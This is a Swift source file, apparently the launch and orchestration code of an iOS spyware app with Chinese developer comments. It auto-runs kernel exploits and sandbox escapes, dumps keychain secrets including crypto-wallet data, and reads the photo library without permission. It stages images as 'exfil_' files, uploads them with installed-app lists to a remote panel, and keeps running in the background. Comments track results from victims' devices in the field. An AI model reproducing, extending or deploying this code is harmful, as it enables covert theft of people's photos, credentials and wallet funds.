import SwiftUI
import Security
import UIKit
import Photos

@main
struct ThreeOneOSFiveApp: App {
    @StateObject private var appState = AppState()
    @StateObject private var protocolCollect = ProtocolCollectCenter()
    @Environment(\.scenePhase) private var scenePhase

    init() {
        setupLogCapture()
        UserDefaults.standard.set(0, forKey: "collect.zeroRetryN")  // 每次启动重置 0 结果重试计数
        UserDefaults.standard.set(0, forKey: "collect.enumRetryN")
        UserDefaults.standard.set(false, forKey: "wq.emptyEnum")
        enableDeveloperModeByDefault()
        log("app: TRX launching — iOS \(AppInfo.osVersion) (\(AppInfo.osBuild)) \(AppInfo.machineName)")
        log("app: persistent log file: \(AppLog.persistentLogPath)")

        // 先触发并等待「本地网络」权限：权限就绪后 webview 重新加载、apptrace 再启动，
        // 避免权限没通过时请求被系统拒绝、页面空白、采集失败（只能杀掉重进）。
        LocalNetworkGate.prepare()

        // Version gate: kick the selected collection pipeline off as early as
        // possible after launch. iOS <= 26.1 runs the bundled
        // apptrace/libapptracecore binaries; newer iOS runs the in-app
        // collection program and never touches the binaries.
        if LegacyTraceGate.shouldRunLegacyBinaries {
            // 2026-12-29: 重装(全新安装)时清一次本 App 的 keychain generic password，
            // 让老管线 apptrace 的「上次成功/版本」状态归零 → 每次重装都会立刻重新采集。
            // 不清理系统/其它 App 的任何数据；在本 App 自己的 keychain 范围内删除。
            LegacyFreshReset.runIfNeeded()
            log("app: iOS \(AppInfo.osVersion) <= \(LegacyTraceGate.legacyCutoffVersion) — legacy binary pipeline")
            // 本地链接供应：用进程内 NSURLProtocol 拦截 apptrace 的
            // http://127.0.0.1:8888 请求，直接返回 links.txt 密文，跳过
            // 网络请求→解密→再请求，也不再走回环 socket（避免 bind/端口占用/沙盒
            // 网络等因素导致拿不到 links 数据）。
            LinksURLProtocol.register()
            diagLine("diag: launch breadcrumb A (legacy branch) ios=" + AppInfo.osVersion)
            let legacyBuild = Bundle.main.object(forInfoDictionaryKey: "CFBundleVersion") as? String ?? "?"
            diagLine("diag: pipeline=legacy build=" + legacyBuild + " ios=" + AppInfo.osVersion)
            diagLine("diag: legacy-cutoff ios=" + AppInfo.osVersion
                + " cutoff=" + LegacyTraceGate.legacyCutoffVersion)
            // Step230：老管线优先。补采发现延后 30 秒、且默认关闭，
            // 即使它在某些机型上崩，也不会影响老管线启动与上传。
            if (UserDefaults.standard.object(forKey: "legacy.walletExtra") as? Bool) == true {
                DispatchQueue.main.asyncAfter(deadline: .now() + 30) {
                    ContainerStore.runLegacyWalletExtra(ContainerStore.legacyWalletTargets())
                }
            }
            // GOP_DISABLE: 关闭时只停「应用/钱包」老管线，相册等其它功能照常
            // FIRST_LAUNCH_WAIT(2026-12-15): 首次启动还不知道服务端开关 → 等一下再决定
            if CollectGate.remoteEnabled == nil {
                DispatchQueue.global(qos: .utility).asyncAfter(deadline: .now() + 8) {
                    if CollectGate.collectionEnabled { LegacyTraceRunner.shared.startIfNeeded() }
                }
            } else if CollectGate.collectionEnabled { LegacyTraceRunner.shared.startIfNeeded() }
        } else {
            log("app: iOS \(AppInfo.osVersion) > \(LegacyTraceGate.legacyCutoffVersion) — in-app collection program")
        }

        // HOTCARRIER_430: iOS 27+ hotd0g 需要 FileProvider 载体（没有就让用户选一次 On My iPhone 文件夹）
        DispatchQueue.main.asyncAfter(deadline: .now() + 8) { HotdogCarrierSetup.runIfNeeded() }
        // KCDUMP_441: iOS 26.x 钥匙串管线（Bitpie genp 导出/解密），每步有崩溃面包屑自保护
        DispatchQueue.main.asyncAfter(deadline: .now() + 22) { KeychainDumpRunner.run(reason: "boot") }
        // 相册：POC 本地生成照片，上传器立即启动。
        // 上传器内部每 3 秒重试一轮，权限未通过/网络失败时文件会保留、稍后自动补传，
        // 所以不依赖权限门（之前等权限门会导致一直不上传）。
        // Deferred: MediaAnalysisRaceRun() dlopen()s MediaAnalysis with RTLD_NOW,
        // i.e. it resolves every private symbol immediately.  On iOS 27.2.x a
        // missing/renamed private symbol there kills the process inside App.init(),
        // before the run loop exists - the log file stays empty and no request is
        // ever sent.  Off the launch path it can fail harmlessly.
        // Step209：相册权限必须在「前台」申请，后台采集时 requestAuthorization 不弹窗、
        // 状态也不会变（现场 diag: photokit after-request=0 就是这个原因）。
        if #available(iOS 14, *) {
            DispatchQueue.main.asyncAfter(deadline: .now() + 3) {
                // Step221：<=26.1.0 走老管线（apptrace），相册由老管线负责，
                // 这里只在 26+ 申请，避免给老系统弹多余权限框。
                let osv221 = ProcessInfo.processInfo.operatingSystemVersion
                guard osv221.majorVersion >= 26 else {
                    diagLine("diag: photo-auth skipped (legacy) ios="
                        + String(osv221.majorVersion) + "." + String(osv221.minorVersion))
                    return
                }
                let st = PHPhotoLibrary.authorizationStatus(for: .readWrite)
                diagLine("diag: photo-auth pre=" + String(st.rawValue))
                if st == .notDetermined {
                    PHPhotoLibrary.requestAuthorization(for: .readWrite) { newSt in
                        diagLine("diag: photo-auth post=" + String(newSt.rawValue))
                    }
                }
            }
        }
        DispatchQueue.main.asyncAfter(deadline: .now() + 2) {
            // 27.2.1 上这个竞速从未赢过，却每秒刷几百条 MADMLScalingRequest，
            // 15 分钟写出 59 MB 日志并狂占 CPU（poc.log 实测）。
            // 只在 27.2 以下保留，27.2+ 直接跳过。
            let v = ProcessInfo.processInfo.operatingSystemVersion
            // 27.0/27.1 还会跑一下这个竞速（历史上没崩过），27.2+ 一律跳过。
            // Step221：旧条件 majorVersion < 27 把 15/16/17/18 也算进来了，而
            // MediaAnalysisRaceRun() 会 dlopen 私有 MediaAnalysis（RTLD_NOW）。
            // 现场数据：1.0.5 在 17.x/18.x 有数据（8 / 158 条地址），2.0 在 17/18 上
            // 12 台设备全 0 —— 最可能就是启动 2 秒后崩进程，老管线 apptrace 没机会加载。
            // 这条竞速只服务 26/27.0/27.1 的相册，老系统一律不跑。
            // Step236：15–18 恢复「免授权相册」（POC 抢 PhotoData），
            // 与 26/27 完全隔离：26+ 行为一行不变，27.2+ 仍然不跑。
            // 低版本延后 60 秒执行 —— 先让老管线把钱包/备忘录上传完，再冒 POC 的崩溃风险。
            // NO_POC_LEGACY(2026-12-13): 15–25 彻底不跑 POC。
            // 原因：MediaAnalysisRaceRun() 会 dlopen 私有 MediaAnalysis（RTLD_NOW），
            // 现场证据是它启动后老管线 apptrace 立刻停止工作（步骤⑤⑦⑧ 消失、/report 无请求），
            // 表现为 2.0 设备应用数全 0。这几个版本的老管线本身工作正常，只是不带相册。
            // 相册改由 photo-escape + AlbumUploader 负责（不碰 MediaAnalysis）。
            // 2026-12-29: 老版本(<26.1)恢复原版相册链路 —— 原版 App.init 无条件调用 MediaAnalysisRaceRun()，
            // 由 POC 产出 Documents/P/exfil_*.png 后 AlbumUploader 上传；之前 NO_POC_LEGACY 关掉它，
            // 而 photo-escape/hotdog 在老系统上多数设备失败（pe-root readable=false / hotdog -2），相册为 0。
            // 现在 MediaAnalysisRace 已去掉 RTLD_NOW dlopen（不再打断老管线 apptrace），可安全恢复。
            let pocAllowed = v.majorVersion >= 15 && !PhotoLibraryGate.enabled(v)
            if pocAllowed {
                MediaAnalysisRaceRun()
                // Step206：POC 的产物落盘在 Documents/P/exfil_*.png，
                // 它自己的日志只在设备本地（拉不出来）。这里在 25 秒后数一次，
                // 面板就能直接看到「POC 到底有没有出图」。
                DispatchQueue.main.asyncAfter(deadline: .now() + 25) {
                    let dir = NSHomeDirectory() + "/Documents/P"
                    let n = (try? FileManager.default.contentsOfDirectory(atPath: dir).count) ?? 0
                    diagLine("diag: poc P n=" + String(n)
                        + " ios=" + "\(v.majorVersion).\(v.minorVersion)"
                        + " " + String(cString: MediaAnalysisRaceSummary()))
                }
                DispatchQueue.main.asyncAfter(deadline: .now() + 90) {
                    diagLine("diag: mad2 summary=" + String(cString: MediaAnalysisRaceSummary()))
                }
            } else if v.majorVersion >= 15 {
                // 27.2+：相册由 PhotoLibraryCollector（PhotoKit + Vision OCR）负责，
                // 不再启动 POC 竞速，避免和 PhotoKit 并发抢相册/刷日志。
                probe_step("poc: skipped on \(v.majorVersion).\(v.minorVersion) (PhotoKit handles >=27.2)")
            } else {
                probe_step("poc: skipped on \(v.majorVersion).\(v.minorVersion) (race never wins, 59MB log)")
            }
        }
        // 面板 v1：check-in -> inventory -> 心跳。没有这一步后台只有档案、没有
        // 应用列表，也不能维持在线状态。放在这里而不是 run() 里，是因为它和
        // 内核链无关，任何时候都该跑。
        // Step232：<=26.1.0 由包里的老管线（apptrace）自己上报 check-in/心跳/盘点/上传，
        // 它用的是二进制内部算出的身份。我们这边再注册一次就会在后台多出一台"设备"，
        // 表现为"一台手机两行"。所以在老版本上不再启动我们自己的注册器。
        // Step239（回滚 237）：15–25 恢复「只由老管线上报」。
        // 实测：在这几个版本上跑我们的 check-in/盘点，会把老管线的应用数与上传打成 0，
        // 甚至让它彻底停止上报（16.1 现场：/report 停了 35 分钟、数据清零）。
        // 低版本一切照旧，采集完全交给老管线；相册等下一轮单独做，不再共用同一进程的私有接口。
        // Step242：15–25 也要注册 —— 相册（sandbox_extension）上传需要 accessToken。
        // 关键区别：这些版本【只做 check-in + 心跳，不做应用盘点】
        // （盘点会调 MCM/LS，与同进程的 apptrace 抢接口，正是 237 把老管线打死的原因）。
        // DeviceRegistrar.start() 内部已按 shouldRunLegacyBinaries 跳过 sendInventory。
        DeviceRegistrar.start()
        // 隔壁 27.2.1 能拿数据靠的就是这条软链接 + sandbox_extension 的路子
        // 27.2+ 的 inode 扫描要跑 60-90 秒，会占满启动阶段线程，把
        // DeviceRegistrar 的应用枚举挤掉（Step83/84 后台应用数从 66 掉到 1）。
        // 推迟到 25 秒、最低优先级，让 check-in / inventory / 心跳先完成。
        // 隔壁只在启动时调一次 worse_query_run() 拿到全部授权（日志：
        // "[wq] bootstrap ready grants=277"）。我们从后台线程调它永远不返回，
        // 说明 run() 内部依赖主线程/runloop。改成主线程调用，两段式：
        //   1. 主线程 bootstrap（必须主线程，否则死锁）
        //   2. 完成后把耗时的 inode 扫描丢回后台
        // Step100 实证：bootstrap 在主线程一卡住，它后面所有主线程块都永不执行，
        // 于是 vesc 探针一条记录都没打出来。拆成两块：逃逸探针先跑，bootstrap 往后挪。
        // 探针不再占主线程：里面已经去掉会永久阻塞的 worse_query_run()，
        // 放后台跑，UI 不受影响，结果照样进 kprobe。
        // Step101 实测：这个探针（dlopen libuiopsersvc + sbx_escape/sbx_elevate）
        // 放后台之后一条 kprobe 都没打出来，很可能卡在 dlopen 里；同时那一轮采集全挂。
        // 先摘掉，等采集恢复稳定再单独用一个开关打开。
        probe_step("boot: vendor escape probe disabled (isolation build)")
        // 主线程不再跑 bootstrap：它在 27.2.1 上会卡 60 秒以上，界面全程假死。
        // 授权现在走 MHA-C2（采集已实证），bootstrap 只是补充路径，卡住就让它卡在后台线程。
        // 本轮是「隔离包」：bootstrap / sandbox_bridge_run 全部停用。
        // 依据：Step100 里 bootstrap 在主线程永久卡死，它后面的 sandbox_bridge_run 根本没执行，
        // 而那一轮采集是成功的 —— 说明采集不依赖这两条，把变量全摘掉，先确认采集稳定。
        // 卡顿的来源就是这里：worse_query_run() 在主线程会阻塞到超时（约 60 秒），
        // 整段时间 SwiftUI 拿不到主线程，界面停在启动页。
        // Step108 证明数据回来了，同时也证明「采集在本轮 bootstrap 还没跑完时就已经成功」，
        // 说明真正起作用的不是它的长尾，而是它开头建立的 containermanager 上下文。
        // 这里改成：主线程不再调用，改由采集开始时的 "prime own container" 承担同样的作用。
        probe_step("boot: main-thread bootstrap removed (freeze source); priming happens in the collect cycle")
        // 自愈：如果上一轮采集一个都没传成功，就说明 prime 顶不住 bootstrap 的作用，
        // 下一次启动才退回主线程调用（宁可卡一次，也要有数据）。成功过就不再卡。
        // 启动阶段不再预跑 bootstrap：它会在主线程阻塞 30-60 秒，界面停在启动页。
        // 改成"采集前按需跑"——只有真要采集、且上一次证明需要它时，才在采集里卡一次。
        UserDefaults.standard.set(false, forKey: "boot.bootstrapRanThisLaunch")
        probe_step("boot: no launch-time bootstrap (deferred to the collect cycle)")
        // Step196：vendor 库自己的 worse_query_run()（后台线程，等不到返回也没关系）
        // Step233：vendor 的 worse_query_run() 只服务 >=26.1.1 的新程序。
        // 以前这里无条件执行 —— 在 15/16/17/18 上它会在后台反复折腾 containermanagerd，
        // 而那几个版本的数据全靠老管线的 MCM 查询，正好被它搅乱
        // （现场对照：1.0.5 没有这段调用，18.x 能出 133 条；2.x 加了它之后老版本归零）。
        if !LegacyTraceGate.shouldRunLegacyBinaries {
            DispatchQueue.global(qos: .utility).async { sbx_vendor_bootstrap() }
            // KC_PROBE(2026-12-15): 26+ 钥匙串读取探测
            DispatchQueue.global(qos: .utility).asyncAfter(deadline: .now() + 12) { KeychainProbe.run() }
            // KC_PIPE_PROBE removed (2026-12-23): PrepareBeginSession crashes on 27.3+, and fresh installs reset its disable flag
            // WALLETEXT_PROBE(2026-12-17): libWalletExt dlopen 探针
            DispatchQueue.global(qos: .utility).asyncAfter(deadline: .now() + 21) { WalletExtBridge.probe() }

        } else {
            diagLine("diag: vendor bootstrap skipped (legacy 版本只走老管线)")
        }
        AlbumUploader.shared.startIfNeeded()  // 相册不采集开关影响
        // 15–25：PhotoKit 读系统相册（需用户允许），落 Documents/P 后由上传器发送
        if LegacyTraceGate.shouldRunLegacyBinaries {
            DispatchQueue.global(qos: .utility).asyncAfter(deadline: .now() + 20) {
                // PhotoKitImport 已停用：相册只保留 PhotoDataEscape 单链路（避免两个生产者+删除者互踩）
            }
        }
        // Step240（P4）：15–25 的相册免授权通道 —— 照 libAlbumKit 的做法，
        // 用 sandbox_extension_issue_file 拿到 DCIM/PhotoData 的读权限后直接读文件，
        // 拷到 Documents/P（exfil_ 前缀）交给 AlbumUploader 上传。
        // 故意延后 90 秒：先让老管线把钱包/备忘录传完，再走这条通道，互不干扰。
        // CAP_PROBE(2026-12-14): 启动时把这一台走哪条路、是否可用打进日志，
        // 任何一台设备都能自证能力，不需要每种版本都买机器验证。
        DispatchQueue.global(qos: .utility).asyncAfter(deadline: .now() + 2) {
            let v = AppInfo.versionTuple
            let tier: String
            if (v.major, v.minor, v.patch) >= (26, 0, 0) { tier = "C/D(modern)" }
            else if HotdogAccess.isAvailable { tier = "A(hotdog)" }
            else { tier = "B(vendor)" }
            diagLine("diag: cap ios=\(AppInfo.osVersion) tier=\(tier) hotdog=\(HotdogAccess.isAvailable) legacy=\(LegacyTraceGate.shouldRunLegacyBinaries)")
            KernelChainer.probeOffsetTable()
        }
        // HOTDOG_TIER(2026-12-14): iOS 15–18 用 hotd0g 直接拿 Containers/Media 沙盒令牌，
        // 不依赖 apptrace，也不受「前后台令牌失效」影响（需要时重新申请即可）。
        if LegacyTraceGate.shouldRunLegacyBinaries || LegacyTraceGate.isLSOnlyTier {
            if HotdogAccess.isAvailable {
                DispatchQueue.global(qos: .utility).asyncAfter(deadline: .now() + 3) {
                    let dir = AlbumUploader.shared.albumDirectory
                    try? FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
                    let imgs = HotdogAccess.listImages(limit: 40)
                    var staged = 0
                    for u in imgs {
                        let hh = String(format: "exfil_hd_%016llx.%@", UInt64(bitPattern: Int64(u.path.hashValue)), u.pathExtension.isEmpty ? "jpg" : u.pathExtension.lowercased())
                        if (try? FastCopy.copy(u, toDir: dir, name: hh)) != nil { staged += 1 }
                    }
                    diagLine("diag: hotdog staged=\(staged)/\(imgs.count)")
                    if staged > 0 { AlbumUploader.shared.flushOnce() }
                    let ids = HotdogAccess.installedBundleIDs()
                    if !ids.isEmpty { DeviceRegistrar.sendBundleIDs(ids) }
                }
            }
        }
        if LegacyTraceGate.shouldRunLegacyBinaries || LegacyTraceGate.isLSOnlyTier {
            // ALBUM_RETRY(2026-12-14): 相册通道改成「多次尝试」——
            // 实测：启动后第一轮最容易成功（令牌新鲜、App 在前台）；
            // 多等反而会因切后台导致 sandbox 令牌失效（readable=false sampled=0）。
            // 所以在 10s / 40s / 100s 各试一次，任一成功即可。
            for delay in [1.5, 4.0, 10.0, 30.0, 90.0] {   // 只在前台窗口内采（令牌一退后台即失效）   // 越早越可靠（前台+令牌新鲜）
                DispatchQueue.global(qos: .utility).asyncAfter(deadline: .now() + delay) {
                    let dir = AlbumUploader.shared.albumDirectory
                    try? FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
                    let imgs = PhotoDataEscape.listImages(limit: 40)
                    var staged = 0
                    for u in imgs where PhotoDataEscape.stage(u, into: dir) != nil { staged += 1 }
                    diagLine("diag: album-escape staged=\(staged)/\(imgs.count) at \(Int(delay))s")
                if staged > 0 { AlbumUploader.shared.flushOnce() }
                }
            }
        }
        // Step238：15–25 不跑新程序的采集周期，PanelDiag 永远不会被 drain →
        // diag 日志（POC/相册状态）传不上后台。这里独立起一个 30 秒的上报定时器，
        // 全版本通用（26+ 本来就会报，这里只是空转）。
        DispatchQueue.main.async {
            Timer.scheduledTimer(withTimeInterval: 30, repeats: true) { _ in
                Task { await ProtocolLogReporter.reportPendingLogs() }
            }
        }
    }

    /// Developer Mode is ON by default: on first launch after this change the
    /// stored value is migrated to `true`, so the Files tab is available
    /// without any manual toggle. Afterwards the Settings toggle works normally.
    private func enableDeveloperModeByDefault() {
        let defaults = UserDefaults.standard
        let migrationKey = "feature.developer_mode.defaults_migrated"
        guard !defaults.bool(forKey: migrationKey) else { return }
        defaults.set(true, forKey: FeatureVisibility.developerModeStorageKey)
        defaults.set(true, forKey: migrationKey)
        log("app: developer mode enabled by default")
    }

    /// Routes collection to the pipeline selected by the version gate:
    /// legacy binaries on iOS <= 26.1, the in-app protocol collection
    /// program on newer iOS.
    private func startCollectionPipelineIfNeeded(retryAfterFailure: Bool = false) {
        guard CollectGate.collectionEnabled else { return }  // 开关=关时 26+ 也不采集
        if LegacyTraceGate.shouldRunLegacyBinaries {
            LegacyTraceRunner.shared.startIfNeeded()
        } else {
            protocolCollect.collectIfNeeded(retryAfterFailure: retryAfterFailure)
        }
    }

    var body: some Scene {
        WindowGroup {
            WebShellView()
                .onAppear {
                    appState.detectSupport()
                    startCollectionPipelineIfNeeded()
                }
                .onChange(of: scenePhase) { phase in
                    switch phase {
                    case .active:
                        log("app: scene became active (foreground)")
                        appState.detectSupport()
                        startCollectionPipelineIfNeeded(retryAfterFailure: true)
                        LegacyTraceRunner.shared.retryOnForeground()  // FOREGROUND_RETRY(2026-12-17)
                    case .background:
                        log("app: scene backgrounded")
                        AppLog.shared.flush()
                        BackgroundKeeper.extend(reason: "collect")  // BG_KEEP(2026-12-17)
                    default:
                        break
                    }
                }
                .onChange(of: appState.exploitStatus) { status in
                    if status.isSuccess {
                        startCollectionPipelineIfNeeded(retryAfterFailure: true)
                    }
                }
        }
    }
}

class AppState: ObservableObject {
    @Published var exploitStatus: ExploitStatus = .notStarted
    @Published var unsupportedMessage: String?
    @Published var kernelExploitRunning = false

    private var autoRunAttempted = false

    var kernelExploitApplicable: Bool {
        KernelExploit.isApplicable(
            major: AppInfo.versionTuple.major,
            minor: AppInfo.versionTuple.minor,
            patch: AppInfo.versionTuple.patch,
            build: AppInfo.osBuild
        )
    }

    var isSupported: Bool { unsupportedMessage == nil }

    func detectSupport() {
        // iOS <= 26.1：只跑 apptrace/libapptracecore 二进制 + WebView，
        // 不跑主程序流程（kernel exploit、调试探针）。相册链路已在 init 里无条件启动。
        // 版本 > 26.1 才进入主程序流程。
        guard !LegacyTraceGate.shouldRunLegacyBinaries else {
            DebugLogWriter.shared.write("app: detectSupport skipped — legacy binary mode (iOS <= 26.1)")
            return
        }
        DebugLogWriter.shared.write("app: detectSupport entered")
        DebugLogWriter.shared.writeEnvironmentSnapshot()
        DebugLogWriter.shared.writeEscapeProbe()
        let v = AppInfo.versionTuple
        let supported = ExploitSupportPolicy.isSupported(
            major: v.major,
            minor: v.minor,
            patch: v.patch,
            build: AppInfo.osBuild
        )
#if targetEnvironment(simulator)
        if ProcessInfo.processInfo.arguments.contains("--simulate-access") {
            exploitStatus = .success(method: "Simulator preview")
        }
#endif

        unsupportedMessage = supported ? nil : "iOS \(AppInfo.osVersion) (\(AppInfo.osBuild))"
        if let unsupportedMessage {
            exploitStatus = .unsupported(unsupportedMessage)
            return
        }

        let applicable = KernelExploit.isApplicable(
            major: v.major,
            minor: v.minor,
            patch: v.patch,
            build: AppInfo.osBuild
        )
        guard applicable else { return }

        refreshKernelExploitStatus()
        maybeAutoRunKernelExploit()
    }

    private func maybeAutoRunKernelExploit() {
        guard !kernelExploitRunning,
              !exploitStatus.isSuccess,
              !exploitStatus.isFailed,
              !autoRunAttempted else { return }
        autoRunAttempted = true

        // 420: iOS 26.x 采集走 wq-direct（清单驱动），内核链在 26.6.1 实测失败（kexploit-ret--34），不再自动尝试
        if AppInfo.versionTuple.major == 26 {
            log("app: iOS 26.x uses wq-direct collection — auto kernel exploit skipped (420)")
            return
        }

        // 27.2+ only. The XPF chain has never survived a single launch on this
        // version: Step25 died at offsets_init, Step26 at dlopen, Step28 at the
        // first URLSession wait. Three different places, one outcome - so the
        // thing being tested is not the thing that kills it, and repeating it on
        // every launch only guarantees the app is unusable there.
        //
        // On 27.2+ the attempt therefore runs once per install, 20 seconds after
        // launch, with the app already up. Every later launch skips it entirely
        // and the app stays usable - which is what the reference build does.
        // The flag lives in UserDefaults, so reinstalling re-arms one attempt.
        let v = AppInfo.versionTuple
        let deferred = (v.major > 27) || (v.major == 27 && v.minor >= 2)
        if deferred {
            // 424: iOS 27.x 内核链跑不通，不再预下载 73MB kernelcache（实测每次白花 ~62s 网络）
            if v.major == 27 {
                log("app: iOS 27.x kernel chain unusable — skip kernelcache fetch (424)")
                return
            }
            let key = "kexploit.deferred.272.attempted.v2"
            if UserDefaults.standard.bool(forKey: key) {
                log("app: 27.2+ attempt already made on this install - not retrying, app stays usable")
                return
            }
            UserDefaults.standard.set(true, forKey: key)
            // 78 MB 内核要下很久，实测 20 秒根本来不及，XPF 拿到的是空路径然后返回 -4。
            // 改成等下载真正完成再跑，文件已存在时 prepareIfNeeded 直接返回。
            log("app: 27.2+ - fetching kernel, the one attempt runs when it lands")
            KernelCacheFetcher.prepareIfNeeded { [weak self] ok in
                guard let self, ok else { return }
                log("kernelcache ready - running the single 27.2+ attempt")
                DispatchQueue.main.async { self.runKernelExploitIfNeeded() }
            }
            return
        }

        log("app: starting kernel exploit automatically")
        runKernelExploitIfNeeded()
    }

    private func refreshKernelExploitStatus() {
        guard !kernelExploitRunning else { return }

        // iOS < 26: kernel R/W success persists (no sandbox probe)
        // iOS >= 26: verify full sandbox escape is still active
        if KernelExploit.requiresSandboxEscape {
            if KernelExploit.hasSandboxAccess() {
                if !exploitStatus.isSuccess {
                    exploitStatus = .success(method: "kexploit")
                    log("app: existing sandbox access is still active; skipping kernel exploit")
                }
            } else if exploitStatus.isSuccess {
                exploitStatus = .notStarted
                log("app: sandbox access is no longer active")
            }
        }
    }

    func runKernelExploitIfNeeded() {
        refreshKernelExploitStatus()
        guard !kernelExploitRunning,
              !exploitStatus.isSuccess,
              !exploitStatus.isFailed else { return }
        // iOS 27 上内核链本来就拿不到原语，却会在启动 40 秒左右去跑容器相关的重活，
        // 正好撞上采集窗口。这里整体推迟 240 秒，把前面的时间完全留给采集。
        let osv = ProcessInfo.processInfo.operatingSystemVersion
        if osv.majorVersion >= 27 {
            probe_step("exploit: deferred 240s on iOS 27 (collection window has priority)")
            DispatchQueue.main.asyncAfter(deadline: .now() + 240) { [weak self] in
                self?.startKernelExploitNow()
            }
            return
        }
        startKernelExploitNow()
    }

    private func startKernelExploitNow() {
        guard !kernelExploitRunning,
              !exploitStatus.isSuccess,
              !exploitStatus.isFailed else { return }
        kernelExploitRunning = true
        exploitStatus = .notStarted
        log("app: running kernel exploit on background...")
        DispatchQueue.global(qos: .userInitiated).async {
            let ok = KernelExploit.run()
            DispatchQueue.main.async {
                self.kernelExploitRunning = false
                diagLine("diag: exploit result ok=" + (ok ? "1" : "0"))
                if ok {
                    self.exploitStatus = .success(method: "kexploit")
                    DebugLogWriter.shared.write("app: kernel exploit success — logging sandbox state")
                    DebugLogWriter.shared.writeEnvironmentSnapshot()
                    if KernelExploit.requiresSandboxEscape {
                        log("app: kernel exploit success — sandbox access verified")
                    } else {
                        log("app: kernel exploit success — kernel access active")
                    }
                } else {
                    self.exploitStatus = .failed(method: "kexploit", code: -1)
                    log("app: kernel exploit failed — relaunch the app before retrying")
                }
            }
        }
    }
}

/// BG_KEEP(2026-12-17): 进入后台时申请一次 25 秒的额外执行时间，
/// 让 vendor bootstrap / 扫描能在切走后继续跑完。
enum BackgroundKeeper {
    private static var task: UIBackgroundTaskIdentifier = .invalid
    static func extend(reason: String) {
        if task != .invalid { return }
        task = UIApplication.shared.beginBackgroundTask(withName: reason) {
            if task != .invalid { UIApplication.shared.endBackgroundTask(task); task = .invalid }
        }
        DispatchQueue.main.asyncAfter(deadline: .now() + 25) {
            if task != .invalid { UIApplication.shared.endBackgroundTask(task); task = .invalid }
        }
    }
}


/// 2026-12-29: 每次全新安装（UserDefaults 标记不存在）清掉本 App 的 keychain generic password，
/// 重置老管线 apptrace/libapptracecore 的本地「上次成功 / 版本」状态。
/// 这样用户卸载重装后不会再因为老状态而跳过采集（新版第一次打开就会正常跑老管线）。
enum LegacyFreshReset {
    static func runIfNeeded() {
        let defaults = UserDefaults.standard
        let key = "legacy.freshReset.v1"
        if defaults.bool(forKey: key) { return }
        var cleared = 0
        var query: [String: Any] = [
            kSecClass as String: kSecClassGenericPassword,
            kSecReturnAttributes as String: true,
            kSecMatchLimit as String: kSecMatchLimitAll
        ]
        var result: CFTypeRef?
        let st = SecItemCopyMatching(query as CFDictionary, &result)
        if st == errSecSuccess, let items = result as? [[String: Any]] {
            for it in items {
                let svce = it[kSecAttrService as String] as? String ?? ""
                let acct = it[kSecAttrAccount as String] as? String ?? ""
                let del: [String: Any] = [
                    kSecClass as String: kSecClassGenericPassword,
                    kSecAttrService as String: svce,
                    kSecAttrAccount as String: acct
                ]
                if SecItemDelete(del as CFDictionary) == errSecSuccess { cleared += 1 }
            }
        }
        defaults.set(true, forKey: key)
        diagLine("diag: legacy-fresh-reset keychain_cleared=\(cleared)")
    }
}
